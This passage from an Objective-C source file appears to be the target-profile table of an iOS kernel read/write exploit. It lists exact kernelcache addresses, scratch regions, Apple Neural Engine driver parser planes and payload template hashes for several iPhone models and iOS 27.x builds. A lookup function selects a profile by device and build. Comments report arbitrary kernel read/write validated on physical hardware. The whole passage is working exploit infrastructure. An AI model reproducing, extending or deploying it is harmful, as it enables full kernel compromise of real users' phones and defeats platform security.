            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        // iPhone Air (iPhone18,4) / iOS 27.2.1 (24B156 / d23). Addresses come
        // from the exact decompressed kernelcache (sha256 d2847124...c359270).
        // The subtype-7 read/zero templates are retargeted to H18 subtype 10
        // by templateNamed:, matching the carriers that passed runtime
        // validation on a physical iPhone Air through the Fluidity adapter.
        .identifier = "iphone18,4-24B156",
        .machine = "iPhone18,4",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead | KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO | KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead | KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO | KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving | KRWCapabilityNoTargetZero |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x4a74000ULL,
        .traceRingBase = 0xfffffe000ba3a300ULL,
        .traceRingCounter = 0xfffffe000ba52300ULL,
        .scratchBase = 0xfffffe000ba7d000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000abf8000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b7cc128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b8cd030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b7cc218ULL,
        .bulkReadDataBase = 0xfffffe000b8cd2ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b7cc150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8cd1d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 10,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        // A20 Pro (iPhone19,3) on 27.0.1.  Every kernel address below comes
        // from the exact 24A446 arm64e.x1 release kernelcache
        // (kernelcache.release.v64).  XNU and the H16 ANE driver are the same
        // binaries as iPhone19,2/24A446 (identical LC_UUID), but the device's
        // kernelcollection is laid out differently: the kernel's __DATA and the
        // writable prelink tail sit 0x48000 lower and its __TEXT_EXEC 0x50000
        // lower, so none of the 24A446 iPhone19,2 addresses carry over.  The
        // driver also carries 19 patched words in its start/stop and power
        // management code; the parser path the carriers depend on is unchanged.
        // host_statistics64 cache table at 0xfffffe000b6f8100, stride 0x28;
        // the same flavor dispatch selects slot 7 for flavor 3, slot 2 for
        // flavor 5 and slot 1 for HOST_VM_INFO64, with the same backing
        // buffers and counts.  The scratch window is the final 0x3000 bytes
        // of anonymous writable padding after tmpfs.__DATA and before
        // __LINKINFO: zero-filled, with no rebase target or code reference.
        // The H16 ANE parser's complete caller chain retains the H18 carrier
        // geometry: x26 at planes 237/238 for reads, x24 at 93/94 for UMAX,
        // and x29 at 105/106 for the bounded zero store.
        .identifier = "iphone19,3-24A446",
        .machine = "iPhone19,3",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x4998000ULL,
        .traceRingBase = 0xfffffe000b95d458ULL,
        .traceRingCounter = 0xfffffe000b975458ULL,
        // Final three page-aligned, zero-filled and unreferenced pages of the
        // anonymous writable prelink tail immediately before __LINKINFO.
        .scratchBase = 0xfffffe000b9a1000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab2c000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b6f8128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b7f9030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b6f8218ULL,
        .bulkReadDataBase = 0xfffffe000b7f92ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b6f8150ULL,
        .bulkReadAckDataBase = 0xfffffe000b7f91d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        // iPhone Duo (iPhone19,4) on the factory-preinstalled 27.1 build
        // 24A94232. The day-one 24A94425 update shares the same XNU kernel
        // version string (27.1.0 ... xnu-13432.2.10~176) and the same
        // arm64e.x1/H16 layout; every address below mirrors the 24A94425 row.
        .identifier = "iphone19,4-24A94232",
        .machine = "iPhone19,4",
        .build = "24A94232",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x49e4000ULL,
        .traceRingBase = 0xfffffe000b9a9c68ULL,
        .traceRingCounter = 0xfffffe000b9c1c68ULL,
        .scratchBase = 0xfffffe000b9ed000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab80000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b744128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b845030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b744218ULL,
        .bulkReadDataBase = 0xfffffe000b8452ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b744150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8451d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        // Exact iPhone19,4 / 24B91034 (iPhone Duo, iOS 27.2.1) kernelcache
        // profile. KASLR, mapped read/write with exact restore passed on
        // physical hardware (two runs). The 27.2.x ANE kext has the 24B156
        // caller geometry; read/write planes and the bulk slots come from
        // that kext and kernelcache. Scratch is the trace-ring tail because
        // the pre-__LINKINFO padding of 24A94425 is occupied on this build.
        // See the profile evidence record.
        .identifier = "iphone19,4-24B91034",
        .machine = "iPhone19,4",
        .build = "24B91034",
        .capabilities = KRWCapabilityBootKCRead | KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO | KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead | KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO | KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving | KRWCapabilityNoTargetZero |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x4a38000ULL,
        .traceRingBase = 0xfffffe000b9feb38ULL,
        .traceRingCounter = 0xfffffe000ba16b38ULL,
        .scratchBase = 0xfffffe000ba13b38ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000abcc000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b798128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b899030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b798218ULL,
        .bulkReadDataBase = 0xfffffe000b8992ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b798150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8991d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 = "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 = "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 = "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 = "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },

    {
        // iPhone 13 Pro (iPhone14,2, A15) on iOS 27.2.1 (24B156).
        // Terminus target profile from OffsetFinder2 on the exact kernelcache.
        // The 24B156 A15 build uses the dedicated socket carrier.
        .identifier = "iphone14,2-24B156",
        .machine = "iPhone14,2",
        .build = "24B156",
            .capabilities = KRWCapabilityBootKCRead | KRWCapabilityBootKCWrite |
                KRWCapabilityUnalignedBufferIO | KRWCapabilityExactRelayRestore |
                KRWCapabilityTransientZeroWrite | KRWCapabilityArbitraryMappedRead |
                KRWCapabilityArbitraryMappedWrite | KRWCapabilityCrossQwordIO |
                KRWCapabilityCrossPageIO | KRWCapabilityNeighborPreserving |
                KRWCapabilityPersistentLifecycle,
            .staticKernelBase = 0xfffffff00700c000ULL,
            .imageSize = 0x3f80000ULL,
            .traceRingBase = 0xfffffff00af4cdd0ULL,
            .traceRingCounter = 0xfffffff00af64dd0ULL,
            .scratchBase = 0xfffffff00af61dd0ULL,
            .scratchSize = 0x3000ULL,
            .textExecBase = 0xfffffff00a1ec000ULL,
            .textExecProbeSize = 0x100000ULL,
            .hostVMInfo64ControlBase = 0xfffffff00ad2c0f0ULL,
            .hostVMInfo64DataBase = 0xfffffff00adba650ULL,
            .hostVMInfo64Size = 0x1a0,
            .bulkReadControlBase = 0xfffffff00ad2c1e0ULL,
            .bulkReadDataBase = 0xfffffff00adba8ecULL,
            .bulkReadFlavor = 3,
            .bulkReadCount = 4,
            .bulkReadAckControlBase = 0xfffffff00ad2c118ULL,
            .bulkReadAckDataBase = 0xfffffff00adba7f0ULL,
            .bulkReadAckFlavor = 5,
            .bulkReadAckCount = 12,
            .readPostObjectLinkOffset = 0x0,
            .readSinkLowPlane = 235,
            .readSinkHighPlane = 236,
            .hwxCPUSubtype = 5,
            .readTemplate = "read_template",
            .readTemplateSize = 65536,
            .readTemplateSHA256 = "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
            .writeTemplate = "write_max_template",
            .writeTemplateSize = 81920,
            .writeTemplateSHA256 = "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
            .writeLowPlane = 91,
            .writeHighPlane = 92,
            .exactBindVectorOffset = 0x160,
            .exactWriteTemplate = "write_exact6_template",
            .exactWriteTemplateSize = 81920,
            .exactWriteTemplateSHA256 = "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
            .zeroTemplate = "zero_template",
            .zeroTemplateSize = 65536,
            .zeroTemplateSHA256 = "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
            .zeroMapCount = 1,
        },
};

const KRWTargetProfile *KRWTargetProfileFind(NSString *machine,
                                             NSString *build) {
    for (size_t i = 0; i < sizeof(kProfiles) / sizeof(kProfiles[0]); ++i) {
        const KRWTargetProfile *profile = &kProfiles[i];
        if ([machine isEqualToString:@(profile->machine)] &&
            [build isEqualToString:@(profile->build)]) {
            return profile;
        }
    }
    return NULL;
}

NSString *KRWTargetProfileName(const KRWTargetProfile *profile) {
    return profile ? @(profile->identifier) : @"unsupported";
}
